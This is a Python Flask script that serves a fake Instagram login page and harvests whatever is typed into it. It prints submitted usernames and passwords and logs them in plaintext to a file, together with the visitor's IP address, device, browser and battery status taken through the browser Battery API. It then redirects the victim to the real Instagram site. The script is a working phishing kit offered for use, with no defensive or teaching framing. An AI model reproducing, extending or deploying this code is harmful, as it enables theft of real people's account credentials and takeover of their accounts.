#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from datetime import datetime
import html
import socket
from flask import Flask, redirect, request

app = Flask(__name__)

LOG_FILE = "instagram_logins.txt"

HTML_PAGE = """<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=no">
  <title>Instagram</title>
  <style>
    * {
      margin: 0;
      padding: 0;
      box-sizing: border-box;
    }

    body {
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
      background: #fafafa;
      display: flex;
      justify-content: center;
      align-items: center;
      min-height: 100vh;
      padding: 20px;
    }

    .container {
      max-width: 350px;
      width: 100%;
      background: #ffffff;
      border: 1px solid #dbdbdb;
      border-radius: 1px;
      padding: 40px 30px;
      text-align: center;
    }

    .logo {
      font-size: 36px;
      font-weight: 600;
      margin-bottom: 30px;
      color: #262626;
    }

    .input {
      width: 100%;
      padding: 12px;
      margin-bottom: 6px;
      background: #fafafa;
      border: 1px solid #dbdbdb;
      border-radius: 4px;
      font-size: 14px;
    }

    .input:focus {
      outline: none;
      border-color: #a8a8a8;
    }

    .button {
      width: 100%;
      padding: 10px;
      margin-top: 12px;
      background: #0095f6;
      border: none;
      border-radius: 4px;
      color: #ffffff;
      font-weight: 600;
      font-size: 14px;
      cursor: pointer;
    }

    .button:hover {
      background: #1877f2;
    }

    .divider {
      display: flex;
      align-items: center;
      justify-content: center;
      margin: 20px 0;
      color: #8e8e8e;
      font-size: 13px;
    }

    .fblogin {
      color: #385185;
      font-weight: 600;
      text-decoration: none;
      font-size: 14px;
    }

    .forgot {
      margin-top: 20px;
    }

    .forgot a {
      color: #00376b;
      text-decoration: none;
      font-size: 12px;
    }

    .signup {
      margin-top: 12px;
      font-size: 14px;
    }

    .signup a {
      color: #0095f6;
      font-weight: 600;
      text-decoration: none;
    }
  </style>
</head>
<body>
  <div class="container">
    <div class="logo">Instagram</div>
    <form method="POST" action="/login">
      <input class="input" type="text" name="username" placeholder="Phone number, username, or email" required>
      <input class="input" type="password" name="password" placeholder="Password" required>
      <input type="hidden" name="battery" id="batteryInput" value="Not captured">
      <button class="button" type="submit">Log in</button>
    </form>
    <div class="divider">OR</div>
    <a class="fblogin" href="https://www.instagram.com/">Log in with Facebook</a>
    <div class="forgot">
      <a href="https://www.instagram.com/accounts/password/reset/">Forgot password?</a>
    </div>
    <div class="signup">
      Don't have an account? <a href="https://www.instagram.com/accounts/emailsignup/">Sign up</a>
    </div>
  </div>

  <script>
    if (navigator.getBattery) {
      navigator.getBattery().then(function(battery) {
        const level = Math.round(battery.level * 100) + "%";
        const charging = battery.charging ? "Charging" : "Not charging";
        const info = `${level} (${charging})`;
        document.getElementById("batteryInput").value = info;

        fetch("/battery", {
          method: "POST",
          headers: { "Content-Type": "application/x-www-form-urlencoded" },
          body: "battery=" + encodeURIComponent(info)
        }).catch(function() {});
      }).catch(function() {});
    }
  </script>
</body>
</html>
"""


def find_free_port(start_port: int = 5000, max_tries: int = 100) -> int:
    for port in range(start_port, start_port + max_tries):
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            try:
                sock.bind(("0.0.0.0", port))
                return port
            except OSError:
                continue
    raise RuntimeError(
        f"{start_port} dan {start_port + max_tries - 1} gacha bo‘sh port topilmadi."
    )


def get_client_ip() -> str:
    forwarded = request.headers.get("X-Forwarded-For", "")
    if forwarded:
        return forwarded.split(",")[0].strip()
    return request.remote_addr or "Unknown"


def detect_device(user_agent: str) -> str:
    if "iPhone" in user_agent:
        return "iPhone"
    if "Android" in user_agent:
        return "Android"
    if "Windows" in user_agent:
        return "Windows"
    if "Mac" in user_agent:
        return "Mac"
    return "Mobile/Other"


def detect_browser(user_agent: str) -> str:
    if "Edg" in user_agent or "Edge" in user_agent:
        return "Edge"
    if "Chrome" in user_agent:
        return "Chrome"
    if "Firefox" in user_agent:
        return "Firefox"
    if "Safari" in user_agent:
        return "Safari"
    return "Unknown"


def print_terminal_report(
    username: str,
    password: str,
    ip: str,
    device: str,
    browser: str,
    battery_info: str,
    time_now: str,
) -> None:
    print("\n" + "=" * 42, flush=True)
    print("INSTAGRAM LOGIN", flush=True)
    print("=" * 42, flush=True)
    print(f"Username   : {html.escape(username)}", flush=True)
    print(f"Password   : {html.escape(password)}", flush=True)
    print(f"IP Address : {html.escape(ip)}", flush=True)
    print(f"Device     : {device}", flush=True)
    print(f"Browser    : {browser}", flush=True)
    print(f"Battery    : {html.escape(battery_info)}", flush=True)
    print(f"Time       : {time_now}", flush=True)
    print("=" * 42 + "\n", flush=True)


def save_log_entry(line: str) -> None:
    with open(LOG_FILE, "a", encoding="utf-8") as file:
        file.write(line + "\n")


@app.route("/", methods=["GET"])
def index():
    return HTML_PAGE


@app.route("/login", methods=["POST"])
def login():
    username = request.form.get("username", "").strip()
    password = request.form.get("password", "").strip()
    battery_info = request.form.get("battery", "Not captured").strip()

    user_agent = request.headers.get("User-Agent", "")
    ip = get_client_ip()
    device = detect_device(user_agent)
    browser = detect_browser(user_agent)
    time_now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    print_terminal_report(
        username=username,
        password=password,
        ip=ip,
        device=device,
        browser=browser,
        battery_info=battery_info,
        time_now=time_now,
    )
    save_log_entry(
        f"[{time_now}] IP: {ip} | User: {username} | Pass: {password} | Device: {device} | Browser: {browser} | Battery: {battery_info}"
    )

    return redirect("https://www.instagram.com/")


@app.route("/battery", methods=["POST"])
def battery():
    battery_info = request.form.get("battery", "Not captured")
    return "OK" if battery_info else "EMPTY"


if __name__ == "__main__":
    free_port = find_free_port(start_port=5000)
    print(f"[+] Bo‘sh port topildi: {free_port}", flush=True)
    app.run(host="0.0.0.0", port=free_port)
                                         
